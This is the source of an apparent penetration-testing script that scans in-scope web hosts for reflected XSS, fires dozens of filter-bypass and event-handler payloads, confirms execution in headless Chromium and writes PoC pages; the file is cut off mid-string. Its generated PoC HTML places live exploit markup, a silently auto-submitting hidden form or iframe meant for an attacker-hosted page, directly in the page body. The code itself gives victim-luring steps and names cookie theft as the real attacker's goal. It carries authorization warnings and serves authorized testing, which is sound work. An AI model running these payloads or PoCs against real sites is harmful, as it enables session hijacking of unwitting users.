#!/usr/bin/env python3
"""verify/xss.py -- active XSS verification against an UNDERTOW engagement's
own recon output.

    python3 verify/xss.py <engagement_folder> [--timeout 10] [--delay 0.2]
                           [--max-candidates 150] [--no-mutations]

This is a separate, explicitly-invoked tool, not part of the default
Stage 0-11 pipeline (see verify/common.py's module docstring and CLAUDE.md's
"verify/" section for why that split exists). It sends real payloads at
in-scope hosts -- make sure the engagement's authorization actually covers
active exploitation testing, not just recon, before running this against a
real client target.

Method, in two stages per candidate:

  1. Context + encoding probe (one request). A random alphanumeric marker,
     immediately followed by each of a fixed set of special characters
     (each tagged with its own letter), is sent as the parameter value.
     Finding the marker in the response tells us WHERE it landed (html body
     text / an HTML attribute / a JS string / an HTML comment -- detect_context())
     and, for each tagged character, whether it survived raw, was dropped, or
     came back as a recognized encoded form -- analyze_char_probe(). That is
     enough to produce a first verdict (verdict_for()) without ever sending
     anything that looks like an attack string.

  2. Mutation escalation (optional, on by default), only for contexts where
     stage 1 didn't already prove the input is flatly encoded-everywhere-safe:
     a battery of real payload variants (HTML_FILTER_BYPASS_MUTATIONS,
     EVENT_HANDLER_PAYLOADS, plus a small JS-string-specific set) is sent one
     at a time; each is checked for byte-for-byte reflection in the response.
     An exact, unmodified reflection in a context stage 1 already showed can
     execute is strong evidence of a real, working bypass -- this is a
     non-browser tool, so DOM-based / JS-sink-mediated execution still needs
     a human (or a headless-browser follow-up) to actually fire the payload
     and watch it run; results are labelled accordingly, never overclaimed.

Output: Loot/xss_verification.txt (human-readable) and
Loot/xss_verification.json (structured, candidate list for a future
grading.py integration) in the target engagement folder.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import shlex
import string
import sys
import time
from pathlib import Path
from urllib.parse import urlsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


# --------------------------------------------------------------- probe chars

PROBE_CHARS = ['<', '>', '"', "'", '`', '/', '(', ')']

# Recognized encoded forms per character, so a transformed-but-safe char can
# be told apart from one that was silently dropped/mangled into something we
# don't recognize (the latter is reported conservatively, never assumed safe).
COMMON_ENCODINGS: dict[str, list[str]] = {
    '<': ['&lt;', '&#60;', '&#x3c;', '&#x3C;', '\\u003c', '\\u003C', '%3C', '%3c'],
    '>': ['&gt;', '&#62;', '&#x3e;', '&#x3E;', '\\u003e', '\\u003E', '%3E', '%3e'],
    '"': ['&quot;', '&#34;', '&#x22;', '&#x22', '\\"', '\\u0022', '%22'],
    "'": ['&#39;', '&apos;', '&#x27;', '&#x27', "\\'", '\\u0027', '%27'],
    '`': ['&#96;', '&#x60;', '\\u0060', '%60'],
    '/': ['&#47;', '\\/', '%2F', '%2f'],
    '(': ['&#40;', '\\u0028', '%28'],
    ')': ['&#41;', '\\u0029', '%29'],
}


class CharResult:
    __slots__ = ("char", "raw_present", "stripped", "encoded_as")

    def __init__(self, char: str, raw_present: bool, stripped: bool, encoded_as: str | None):
        self.char = char
        self.raw_present = raw_present
        self.stripped = stripped
        self.encoded_as = encoded_as

    def label(self) -> str:
        if self.raw_present:
            return "raw"
        if self.encoded_as:
            return f"encoded({self.encoded_as})"
        return "stripped/unknown"


def build_probe_value(marker: str) -> str:
    tags = string.ascii_uppercase
    parts = [marker]
    for tag, ch in zip(tags, PROBE_CHARS):
        parts.append(f"{tag}{ch}")
    return "".join(parts)


def analyze_char_probe(response_text: str, marker: str) -> dict[str, CharResult] | None:
    idx = response_text.find(marker)
    if idx == -1:
        return None
    tail = response_text[idx + len(marker): idx + len(marker) + 600]
    results: dict[str, CharResult] = {}
    for tag, ch in zip(string.ascii_uppercase, PROBE_CHARS):
        tag_pos = tail.find(tag)
        if tag_pos == -1:
            results[ch] = CharResult(ch, raw_present=False, stripped=True, encoded_as=None)
            continue
        after = tail[tag_pos + 1: tag_pos + 1 + 12]
        if after.startswith(ch):
            results[ch] = CharResult(ch, raw_present=True, stripped=False, encoded_as=None)
            continue
        found_enc = next((e for e in COMMON_ENCODINGS.get(ch, []) if after.startswith(e)), None)
        if found_enc:
            results[ch] = CharResult(ch, raw_present=False, stripped=False, encoded_as=found_enc)
        else:
            results[ch] = CharResult(ch, raw_present=False, stripped=True, encoded_as=None)
    return results


# --------------------------------------------------------------- context detection

def detect_context(response_text: str, marker: str) -> str:
    """Heuristic, best-effort classification of where the marker landed.
    Deliberately conservative: anything it can't confidently place is
    returned as 'needs_manual_review' rather than guessed."""
    idx = response_text.find(marker)
    if idx == -1:
        return "not_reflected"
    before = response_text[max(0, idx - 300): idx]

    last_script_open = before.rfind("<script")
    last_script_close = before.rfind("</script>")
    if last_script_open > last_script_close:
        tail_before = before[last_script_open:]
        dq = tail_before.count('"') - tail_before.count('\\"')
        sq = tail_before.count("'") - tail_before.count("\\'")
        if dq % 2 == 1:
            return "js_double_quoted_string"
        if sq % 2 == 1:
            return "js_single_quoted_string"
        return "js_raw"

    if before.rfind("<!--") > before.rfind("-->"):
        return "html_comment"

    last_lt = before.rfind("<")
    last_gt = before.rfind(">")
    if last_lt > last_gt:
        tag_tail = before[last_lt:]
        dq_idx = tag_tail.rfind('"')
        sq_idx = tag_tail.rfind("'")
        if dq_idx > sq_idx and tag_tail[: dq_idx + 1].count('"') % 2 == 1:
            return "html_attr_double_quoted"
        if sq_idx > dq_idx and tag_tail[: sq_idx + 1].count("'") % 2 == 1:
            return "html_attr_single_quoted"
        return "html_attr_unquoted_or_tagname"

    return "html_body"


EXEC_CHARS_BY_CONTEXT: dict[str, list[str]] = {
    "html_body": ['<', '>'],
    "html_attr_double_quoted": ['"', '<', '>'],
    "html_attr_single_quoted": ["'", '<', '>'],
    "js_double_quoted_string": ['"'],
    "js_single_quoted_string": ["'"],
}

# Contexts where the fixed 8-char probe can't fully characterise the risk
# (an unquoted attribute breaks on a raw space, which isn't one of our probe
# chars; an HTML comment needs "-->" specifically) -- always hand these to a
# human rather than asserting a verdict our probe can't actually support.
ALWAYS_MANUAL_CONTEXTS = {"html_attr_unquoted_or_tagname", "html_comment", "js_raw"}


def verdict_for(context: str, chars: dict[str, CharResult]) -> str:
    if context == "not_reflected":
        return "not_reflected"
    if context in ALWAYS_MANUAL_CONTEXTS:
        return "needs_manual_review"
    needed = EXEC_CHARS_BY_CONTEXT.get(context, ['<', '>'])
    if all(chars[c].raw_present for c in needed if c in chars):
        return "reflected_unescaped_exec"
    if context in ("js_double_quoted_string", "js_single_quoted_string"):
        # the breakout quote is still encoded, so this exact sink can't be
        # broken out of -- but the value sits unescaped inside a JS string
        # literal the app may hand to another sink (JSON API response fed to
        # a second page, etc.); confirmed real case this session:
        # ginandjuice.shop's /catalog/subscribe reflected unescaped into a
        # JSON string with no working breakout found via curl alone.
        return "reflected_encoded_nonexec_followup"
    return "reflected_encoded"


# --------------------------------------------------------------- mutation batteries

CORE_CALL = "alert(document.domain)"


def _breakout_prefix(context: str) -> str:
    if context == "html_attr_double_quoted":
        return '">'
    if context == "html_attr_single_quoted":
        return "'>"
    return ""  # html_body / js_raw: already free to open a new tag


def html_filter_bypass_mutations(context: str) -> list[tuple[str, str]]:
    """15 variants of a <script>-based alert, each defeating a different
    class of naive filter. The char probe already tells us whether raw
    '<'/'>'/quote characters pass through at all -- these test whether the
    ASSEMBLED, recognizable payload still gets through even when the
    characters that make it up are individually allowed, since a
    keyword/signature-based filter is a layer independent of character-level
    output encoding."""
    pre = _breakout_prefix(context)
    core = CORE_CALL
    b64 = base64.b64encode(core.encode()).decode()
    payloads = [
        ("plain", f"<script>{core}</script>"),
        ("case_variation", "<ScRiPt>alert(document.domain)</sCriPt>"),
        # Defeats a single-pass literal-substring stripper: removing the one
        # inner "<script>" match leaves "<scr" + "ipt>" = "<script>" again.
        ("nested_tag_strip_opening", f"<scr<script>ipt>{core}</script>"),
        ("nested_tag_strip_closing", f"<script>{core}</scr</script>ipt>"),
        # A JS comment is a no-op between a reference and its call -- defeats
        # a filter matching the exact adjacent substring "alert(" or ")</script>".
        ("inline_comment_split", f"<script>/**/alert/**/(document.domain)/**/</script>"),
        # The real "concatenated strings" bypass: the literal substring
        # "alert" never appears -- 'al'+'ert' is only joined into that string
        # by the JS engine at runtime, via bracket-notation property access.
        ("bracket_notation_concat", "<script>window['al'+'ert'](document.domain)</script>"),
        ("bracket_notation_fromcharcode",
         "<script>window[String.fromCharCode(97,108,101,114,116)](document.domain)</script>"),
        # Only meaningful if the backend decodes percent-encoding twice; the
        # literal wire bytes below are %253C (NOT further encoded by us), so
        # a single server-side decode pass yields %3C text, not "<". A
        # genuine double-decode bug is what would turn this into a real "<".
        ("double_url_encoded", "%253Cscript%253Ealert(document.domain)%253C/script%253E"),
        ("html_entity_named", "&lt;script&gt;alert(document.domain)&lt;/script&gt;"),
        ("html_entity_decimal", "&#60;script&#62;alert(document.domain)&#60;/script&#62;"),
        ("html_entity_hex", "&#x3C;script&#x3E;alert(document.domain)&#x3C;/script&#x3E;"),
        # Legacy null-byte truncation bug class: a filter whose own string
        # handling stops at \x00 may see only the text before it, while the
        # actual reflected output (most modern runtimes aren't null-terminated)
        # still carries everything after it.
        ("null_byte_split", f"<script>{core[:5]}\x00{core[5:]}</script>"),
        # Self-contained: the literal word "alert" never appears in the
        # request at all, it's reconstructed from base64 at execution time.
        ("base64_eval_img", f"<img src=x onerror=eval(atob('{b64}'))>"),
        # No "script" substring anywhere -- defeats a filter that only
        # blocks that one keyword and misses other executable tags.
        ("svg_onload_no_script_kw", "<svg onload=alert(document.domain)>"),
        ("object_data_no_script_kw", "<object data=javascript:alert(document.domain)>"),
    ]
    return [(name, pre + payload) for name, payload in payloads]


def event_handler_payloads(context: str) -> list[tuple[str, str]]:
    """15 established event-handler/tag combinations, for when a filter
    blocks '<script'/'alert(' specifically but misses the long tail of other
    DOM event handlers and executable tags."""
    pre = _breakout_prefix(context)
    core = CORE_CALL
    payloads = [
        ("svg_onload", f"<svg onload={core}>"),
        ("img_onerror", f"<img src=x onerror={core}>"),
        ("input_autofocus_onfocus", f"<input autofocus onfocus={core}>"),
        ("select_autofocus_onfocus", f"<select autofocus onfocus={core}>"),
        ("textarea_autofocus_onfocus", f"<textarea autofocus onfocus={core}>"),
        # Deprecated/removed in current browsers -- kept for legacy-stack coverage,
        # same framework-aware philosophy the rest of UNDERTOW follows.
        ("keygen_autofocus_onfocus", f"<keygen autofocus onfocus={core}>"),
        ("details_ontoggle", f"<details open ontoggle={core}>"),
        ("marquee_onstart", f"<marquee onstart={core}>"),
        ("video_source_onerror", f"<video><source onerror={core}></video>"),
        ("audio_onerror", f"<audio src=x onerror={core}>"),
        ("iframe_src_javascript_uri", f"<iframe src=javascript:{core}>"),
        # Context-dependent reliability: only fires if this lands somewhere
        # the engine still treats as defining <body>'s own onload.
        ("body_onload", f"<body onload={core}>"),
        ("div_onpointerenter",
         f"<div onpointerenter={core} style=position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999>"),
        ("a_href_javascript_uri", f"<a href=javascript:{core}>click"),
        ("object_data_javascript_uri", f"<object data=javascript:{core}>"),
    ]
    return [(name, pre + payload) for name, payload in payloads]


def js_string_bypass_mutations(context: str) -> list[tuple[str, str]]:
    """A smaller, separate set for js_double_quoted_string /
    js_single_quoted_string contexts specifically -- these target the JS
    engine's own string-literal decoding, not HTML parsing, so a
    <script>-tag payload makes no sense here."""
    core = CORE_CALL
    return [
        ("plain", direct_exec_payload(context)),
        # The JS engine itself decodes \uXXXX as part of normal string-literal
        # parsing -- this bypasses a filter that only pattern-matches a raw
        # quote character, since no literal quote appears in the request.
        ("unicode_escape_quote_dq", f"\\u0022;{core};//"),
        ("unicode_escape_quote_sq", f"\\u0027;{core};//"),
        # Classic trailing-backslash bypass: if the filter naively inserts
        # its own escaping backslash before any quote it finds, supplying our
        # own trailing backslash first can cause the two to pair up,
        # un-escaping the quote that follows.
        ("trailing_backslash_dq", f"\\\";{core};//"),
        ("trailing_backslash_sq", f"\\';{core};//"),
        # Unicode line/paragraph separators: some engines/transpilers treat
        # these as a statement terminator without needing a quote at all.
        ("unicode_line_separator", f"\u2028{core}\u2028"),
    ]


# --------------------------------------------------------------- per-candidate run

def probe_candidate(session, cand: "common.Candidate", hosts: set[str], timeout: float):
    marker = common.random_marker()
    probe_value = build_probe_value(marker)
    try:
        if cand.method == "POST":
            resp = session.post(
                cand.url.split("?", 1)[0], data={cand.param: probe_value},
                timeout=timeout, allow_redirects=True,
            )
        else:
            test_url = common.set_param(cand.url, cand.param, probe_value)
            if not common.is_inscope_url(test_url, hosts):
                return None
            resp = common.get_inscope(session, test_url, hosts, timeout=timeout)
    # ValueError: requests parses a redirect Location header even when not
    # following it, and a payload-mangled Location raises ValueError (not a
    # RequestException) -- see common.get_inscope's docstring.
    except (requests.exceptions.RequestException, ValueError) as exc:
        return {"error": str(exc)}

    text = resp.text
    context = detect_context(text, marker)
    chars = analyze_char_probe(text, marker)
    if chars is None:
        return {
            "marker": marker, "status": resp.status_code, "context": "not_reflected",
            "chars": {}, "verdict": "not_reflected", "mutations": [],
        }
    verdict = verdict_for(context, chars)
    return {
        "marker": marker, "status": resp.status_code, "context": context,
        "chars": {c: r.label() for c, r in chars.items()}, "verdict": verdict,
        "mutations": [],
    }


def run_mutations(session, cand: "common.Candidate", hosts: set[str], context: str, timeout: float, delay: float):
    results = []
    if context in ("js_double_quoted_string", "js_single_quoted_string"):
        battery = js_string_bypass_mutations(context)
    else:
        battery = html_filter_bypass_mutations(context) + event_handler_payloads(context)

    for name, payload in battery:
        time.sleep(delay)
        # Wrap in unique markers rather than checking `payload in resp.text`
        # directly: a server that escapes a character ADJACENT to ours (e.g.
        # doubling a backslash right before a quote we supplied) can leave
        # our shorter payload trivially contained inside the longer escaped
        # string, substring-matching as a false "intact". Markers pin down
        # both ends so any inserted/removed character anywhere in or next to
        # the payload breaks the exact match instead.
        lmark, rmark = common.random_marker("utwL"), common.random_marker("utwR")
        wrapped = f"{lmark}{payload}{rmark}"
        try:
            if cand.method == "POST":
                resp = session.post(
                    cand.url.split("?", 1)[0], data={cand.param: wrapped},
                    timeout=timeout, allow_redirects=True,
                )
            else:
                test_url = common.set_param(cand.url, cand.param, wrapped)
                if not common.is_inscope_url(test_url, hosts):
                    continue
                resp = common.get_inscope(session, test_url, hosts, timeout=timeout)
            intact = f"{lmark}{payload}{rmark}" in resp.text
        # ValueError alongside RequestException: a payload-mangled redirect
        # Location raises ValueError out of requests (see common.get_inscope).
        except (requests.exceptions.RequestException, ValueError) as exc:
            results.append({"name": name, "payload": payload, "error": str(exc)})
            continue
        results.append({"name": name, "payload": payload, "reflected_intact": intact})
    return results


ESCALATE_VERDICTS = {
    "reflected_unescaped_exec", "reflected_encoded_nonexec_followup", "reflected_encoded",
}

# Mutations that only prove anything given an extra, unverified downstream
# step (a double percent-decode, a second HTML-entity decode) -- an "intact"
# result on one of these is real diagnostic signal, but promoting it straight
# to "here is your confirmed PoC payload" would overclaim.
NEEDS_SECONDARY_DECODE = {
    "double_url_encoded", "html_entity_named", "html_entity_decimal", "html_entity_hex",
}
# null_byte_split's payload contains a literal \x00: real, but no POSIX argv
# can carry one, so it can never be the copy-pasteable PoC even when intact.
NOT_POC_SAFE = NEEDS_SECONDARY_DECODE | {"null_byte_split"}


def direct_exec_payload(context: str) -> str:
    """The real, minimal payload a context that passes verdict_for()'s
    required raw characters would need -- this is only a hypothesis until a
    mutation run actually sends it and confirms it lands intact (its own
    'plain' battery entry does exactly that). The per-character probe alone
    never proves an assembled, recognizable payload survives a keyword/
    signature filter layered on top of character-level encoding -- see
    CLAUDE.md's verify/ notes for the real false-positive this caused before
    the fix (a WAF that strips the literal word "script" still passed every
    individual character probe raw)."""
    if context == "js_double_quoted_string":
        return f'";{CORE_CALL};//'
    if context == "js_single_quoted_string":
        return f"';{CORE_CALL};//"
    return _breakout_prefix(context) + f"<script>{CORE_CALL}</script>"


def classify_confirmed(mutations: list[dict]):
    """(confirmed, payload, evidence_name) -- confirmed only on verified
    mutation evidence (every battery includes a 'plain' entry equal to
    direct_exec_payload(), so this still prefers the simplest PoC when it
    actually survived); the char-probe verdict alone is never enough, since
    it can't see a keyword/signature filter layered over character-level
    encoding. Never promotes a NOT_POC_SAFE mutation even if it reflected
    intact."""
    plain = next((m for m in mutations if m["name"] == "plain" and m.get("reflected_intact")), None)
    if plain:
        return True, plain["payload"], "plain"
    for m in mutations:
        if m.get("reflected_intact") and m["name"] not in NOT_POC_SAFE:
            return True, m["payload"], m["name"]
    return False, None, None


def build_poc_curl(cand: "common.Candidate", payload: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={payload}')} {shlex.quote(base)}")
    url = common.set_param(cand.url, cand.param, payload)
    return f"curl -sk {shlex.quote(url)}"


def browser_verify(url: str, out_path: Path, timeout_s: float) -> dict:
    """Navigate a real headless Chromium to the PoC URL and watch for the
    payload's own alert() to actually fire -- this is the one part of the
    tool that proves real execution rather than just 'the server didn't
    transform our text'. Screenshot is saved regardless, as evidence either
    way. GET-only: a POST PoC can't be replayed by a plain page.get()."""
    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options
        from selenium.webdriver.chrome.service import Service
    except ImportError:
        return {"available": False, "error": "selenium not installed"}

    chromium = common.find_binary(common.CHROMIUM_BINARIES)
    chromedriver = common.find_binary(common.CHROMEDRIVER_BINARIES)
    if not chromium or not chromedriver:
        return {"available": False, "error": "chromium/chromedriver binary not found"}

    from selenium.common.exceptions import NoAlertPresentException, UnexpectedAlertPresentException

    opts = Options()
    opts.binary_location = chromium
    opts.add_argument("--headless=new")
    opts.add_argument("--no-sandbox")
    opts.add_argument("--ignore-certificate-errors")
    opts.add_argument("--window-size=1280,900")
    service = Service(executable_path=chromedriver)
    driver = None
    try:
        driver = webdriver.Chrome(options=opts, service=service)
        driver.set_page_load_timeout(timeout_s)
        try:
            driver.get(url)
        except Exception:
            pass  # a dialog firing mid-load can itself raise here -- still checked below

        # get() can return before the page's own <script> has actually run,
        # so a dialog check immediately after it is a real race, not a
        # reliable negative -- poll briefly before giving up.
        fired_message = None
        for _ in range(10):
            try:
                alert = driver.switch_to.alert
                fired_message = alert.text
                alert.accept()
                break
            except NoAlertPresentException:
                time.sleep(0.3)
            except Exception:
                break

        shot_ok = True
        try:
            driver.save_screenshot(str(out_path))
        except UnexpectedAlertPresentException:
            # the dialog appeared between our poll above and this call --
            # that's itself proof it fired; accept it and retry the shot.
            if fired_message is None:
                try:
                    alert = driver.switch_to.alert
                    fired_message = alert.text
                    alert.accept()
                except Exception:
                    pass
            try:
                driver.save_screenshot(str(out_path))
            except Exception:
                shot_ok = False
        except Exception:
            shot_ok = False
        return {
            "available": True, "fired": fired_message is not None,
            "message": fired_message, "screenshot_saved": shot_ok, "error": None,
        }
    except Exception as exc:
        return {"available": True, "fired": False, "message": None,
                "screenshot_saved": False, "error": str(exc)}
    finally:
        if driver is not None:
            try:
                driver.quit()
            except Exception:
                pass


def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    """A standalone, professional PoC document for one confirmed finding --
    separate from the aggregate xss_verification.txt/.json, meant to be
    handed to a client/dev team as its own self-contained artifact (hence
    the inline CSS, no external assets besides the screenshot sitting next
    to it in the same folder)."""
    host = urlsplit(cand.url).hostname or cand.url
    context = row["context"]
    evidence_name = row["evidence_name"]
    browser_confirmed = row["browser_confirmed"]

    esc_param = html.escape(cand.param)
    esc_payload = html.escape(row["evidence_payload"])
    esc_url = html.escape(cand.url)

    if cand.method == "GET":
        # Embedded in a visible iframe, not an immediate window.location
        # redirect -- a redirect would navigate the whole tab away before a
        # reader (or the victim) ever saw this page's description/impact
        # text. The iframe demonstrates execution in place and keeps the
        # document itself readable.
        esc_poc_url = html.escape(poc_url, quote=True)
        poc_code = (
            "<!-- Host this file on an external/attacker-controlled origin.\n"
            "     The iframe below loads the confirmed reflected-XSS URL, executing\n"
            "     the payload in the target site's own origin with the viewer's session. -->\n"
            f'<iframe src="{esc_poc_url}" '
            'style="width:100%;height:320px;border:1px solid #ccc;border-radius:4px;"></iframe>'
        )
        steps = [
            "Host this file on an attacker-controlled web server (e.g. https://attacker.example/poc.html).",
            f"Get an authenticated victim on {html.escape(host)} to open the hosted link "
            "(phishing link, malicious ad, etc.), or open it yourself to verify.",
            "The embedded iframe loads the vulnerable URL with the confirmed payload.",
            "Observe the JavaScript executing in the target's own origin "
            f"({html.escape(host)}) inside the iframe -- this PoC uses alert(document.domain) "
            "as a harmless proof; a real attacker would substitute code to steal "
            "document.cookie/local storage, perform actions as the victim, or pivot further.",
        ]
    else:
        esc_action = html.escape(cand.url.split("?", 1)[0], quote=True)
        poc_code = (
            "<!-- Host this file on an external/attacker-controlled origin.\n"
            "     The hidden form auto-submits into a hidden iframe (not the main\n"
            "     document) so the victim's browser sends the confirmed payload to the\n"
            "     vulnerable endpoint as themselves, silently, while this page stays put. -->\n"
            '<iframe name="utw_poc_target" style="display:none;"></iframe>\n'
            f'<form id="poc" action="{esc_action}" method="POST" target="utw_poc_target">\n'
            f'  <input type="hidden" name="{esc_param}" value="{esc_payload}">\n'
            "</form>\n"
            "<script>document.getElementById('poc').submit();</script>"
        )
        steps = [
            "Host this file on an attacker-controlled web server (e.g. https://attacker.example/poc.html).",
            f"Get an authenticated victim on {html.escape(host)} to open the hosted link.",
            "The page silently auto-submits a hidden POST form carrying the confirmed payload "
            "into a hidden iframe.",
            "Observe the payload executing in the response the vulnerable endpoint renders back "
            "-- POST findings are not auto-confirmed in a real browser by this tool "
            "(see Environment below), so a manual check of the rendered response is recommended.",
        ]

    if browser_confirmed:
        severity = "Critical"
        impact = (
            "Confirmed via live, automated execution in a real headless-Chromium browser -- "
            f"the payload's alert() fired for real, proving arbitrary JavaScript execution in "
            f"{html.escape(host)}'s own origin, not just a server-side reflection. An attacker "
            "who gets a victim to load the PoC page while authenticated can steal session "
            "cookies/tokens, perform actions as the victim (CSRF-style), deface the page, or "
            "pivot to further client-side attacks."
        )
        environment = [
            "Headless Chromium (automated verification) -- payload execution independently confirmed",
            f"Target: {html.escape(host)}",
        ]
    else:
        severity = "High"
        impact = (
            "Server-side reflection confirmed byte-for-byte intact (the assembled payload survived "
            "whatever filtering/encoding is in place, unmodified). Real-browser execution has not "
            "yet been automatically confirmed for this finding -- manual verification in a browser "
            "is recommended before treating this as a fully proven, exploitable finding, especially "
            "for a POST-based parameter. If it executes, the same impact applies as any confirmed "
            f"XSS: session/token theft, CSRF-style actions as the victim, defacement, or further "
            f"client-side pivoting against {html.escape(host)}."
        )
        environment = [
            "Manual verification recommended (current Chrome/Firefox)",
            f"Target: {html.escape(host)}",
        ]

    description = (
        f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} reflects "
        f"attacker-controlled input into a <code>{html.escape(context)}</code> context without "
        f"sufficient sanitization. The <code>{html.escape(evidence_name)}</code> payload variant "
        "was sent and reflected byte-for-byte intact in the server's response"
        + (", and was independently confirmed to execute via headless-browser automation."
           if browser_confirmed else ".")
    )

    evidence_block = ""
    if row.get("screenshot"):
        evidence_block = (
            '<div class="evidence"><h3>Evidence</h3>'
            "<p>Screenshot captured by automated headless-browser verification:</p>"
            '<img src="screenshot.png" alt="XSS PoC screenshot"></div>'
        )

    # poc_code is placed live/unescaped, not wrapped in <pre><code> --
    # per the house PoC template, this IS the functioning exploit markup:
    # hosting this file and having a victim open it is what fires the
    # payload against the real target. Wrapping it in <pre> would make the
    # browser parse the raw, unescaped <script>/<form> as real markup
    # anyway (preformatting doesn't stop tag parsing), just confusingly --
    # so it's placed as the live body content the template always intended.
    poc_block = (
        '<p class="meta">(Live PoC markup below -- hosting this file and having a victim '
        "open it executes the exploit against the real target; view this file's source "
        "to read the code without running it.)</p>\n" + poc_code
    )

    return common.render_poc_html(
        title=f"Reflected XSS PoC - {host}",
        vuln_type="Reflected Cross-Site Scripting (XSS)",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity=severity, description=description, impact=impact,
        poc_block=poc_block,
        steps=steps, environment=environment, evidence_block=evidence_block,
    )


def _safe_text(s: str) -> str:
    """Escape control characters (notably the literal \\x00 the
    null_byte_split mutation embeds) before writing to the human-readable
    .txt report -- a raw embedded NUL turns the whole file into something
    every text tool treats as binary."""
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/xss.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-mutations", action="store_true")
    ap.add_argument("--no-browser", action="store_true",
                     help="skip real-browser execution confirmation + screenshots")
    ap.add_argument("--browser-timeout", type=float, default=10.0)
    args = ap.parse_args()

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/xss.py sends live XSS probe/payload requests at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "xss", hosts)
    if not candidates:
        print("no XSS candidates found (checked Loot/vuln_candidates/xss.txt, "
              "Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    browser_ok = not args.no_browser and common.browser_available()
    if args.no_browser:
        print("[*] --no-browser: confirmed findings will get a curl PoC only, no screenshot/execution proof")
    elif not browser_ok:
        print("[*] no chromium+chromedriver found -- confirmed findings will get a curl PoC only, "
              "no screenshot/execution proof")

    session = common.build_session()
    report_rows = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        time.sleep(args.delay)
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url} param={cand.param} "
              f"(source: {cand.source})")
        # Belt-and-braces: probe_candidate and run_mutations catch their own
        # request errors, but an unforeseen exception in either must cost one
        # candidate row -- not the whole run (a crash before the output files
        # are written loses every finding; that exact failure happened against
        # the Northstar testbed). Anything unexpected becomes an error row.
        try:
            probe = probe_candidate(session, cand, hosts, args.timeout)
        except Exception as exc:  # noqa: BLE001
            probe = {"error": f"{type(exc).__name__}: {exc}"}
        if probe is None:
            continue
        if "error" in probe:
            print(f"    -> request error: {probe['error']}")
            report_rows.append({
                "url": cand.url, "param": cand.param, "method": cand.method,
                "source": cand.source, "error": probe["error"],
            })
            continue

        print(f"    -> context={probe['context']}  verdict={probe['verdict']}")
        if not args.no_mutations and probe["verdict"] in ESCALATE_VERDICTS:
            try:
                probe["mutations"] = run_mutations(
                    session, cand, hosts, probe["context"], args.timeout, args.delay,
                )
            except Exception as exc:  # noqa: BLE001
                # keep the char-probe evidence; nothing confirms without
                # mutation hits, so this stays honest
                probe["mutations"] = []
                print(f"    -> mutation stage aborted ({type(exc).__name__}: {exc}) "
                      "-- keeping char-probe evidence, no confirmed status")
            hits = [m for m in probe["mutations"] if m.get("reflected_intact")]
            if hits:
                print(f"    -> {len(hits)}/{len(probe['mutations'])} mutation payload(s) "
                      f"reflected byte-for-byte intact: "
                      + ", ".join(m["name"] for m in hits))

        confirmed, evidence_payload, evidence_name = classify_confirmed(probe["mutations"])
        row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, **probe,
            "confirmed": confirmed, "evidence_name": evidence_name,
            "evidence_payload": evidence_payload, "poc_curl": None,
            "browser_confirmed": False, "browser_message": None, "screenshot": None,
            "poc_html": None,
        }

        if confirmed:
            row["poc_curl"] = build_poc_curl(cand, evidence_payload)
            print(f"    -> CONFIRMED via {evidence_name}")
            print(f"       PoC: {row['poc_curl']}")

            poc_url = common.set_param(cand.url, cand.param, evidence_payload)
            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "xss", finding_index, host, cand.param)

            if browser_ok and cand.method == "GET":
                time.sleep(args.delay)
                png_path = finding_dir / "screenshot.png"
                bres = browser_verify(poc_url, png_path, args.browser_timeout)
                if bres.get("available") and bres.get("screenshot_saved"):
                    row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                if bres.get("fired"):
                    row["browser_confirmed"] = True
                    row["browser_message"] = bres.get("message")
                    print(f"       browser-confirmed: alert fired ({bres.get('message')!r}), "
                          f"screenshot saved")
                elif bres.get("error"):
                    print(f"       browser verification error: {bres['error']}")
            elif confirmed and cand.method == "POST":
                print("       (POST finding -- no browser screenshot/confirmation in this version)")

            poc_html_text = build_poc_html(cand, row, poc_url)
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(poc_html_text, encoding="utf-8")
            row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {row['poc_html']}")

        report_rows.append(row)

    out_json = root / "Loot" / "xss_verification.json"
    out_txt = root / "Loot" / "xss_verification.txt"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")

    lines = [
        "UNDERTOW verify/xss.py -- active XSS verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: not_reflected | reflected_encoded (safe) | "
        "reflected_encoded_nonexec_followup (unescaped but this sink can't "
        "execute it directly -- check for a second consumer) | "
        "reflected_unescaped_exec (confirmed: this context will run it) | "
        "needs_manual_review (context the automated probe can't characterise "
        "safely) | not tested further unless real reflection was found.",
        "'reflected byte-for-byte intact' on a mutation payload proves the "
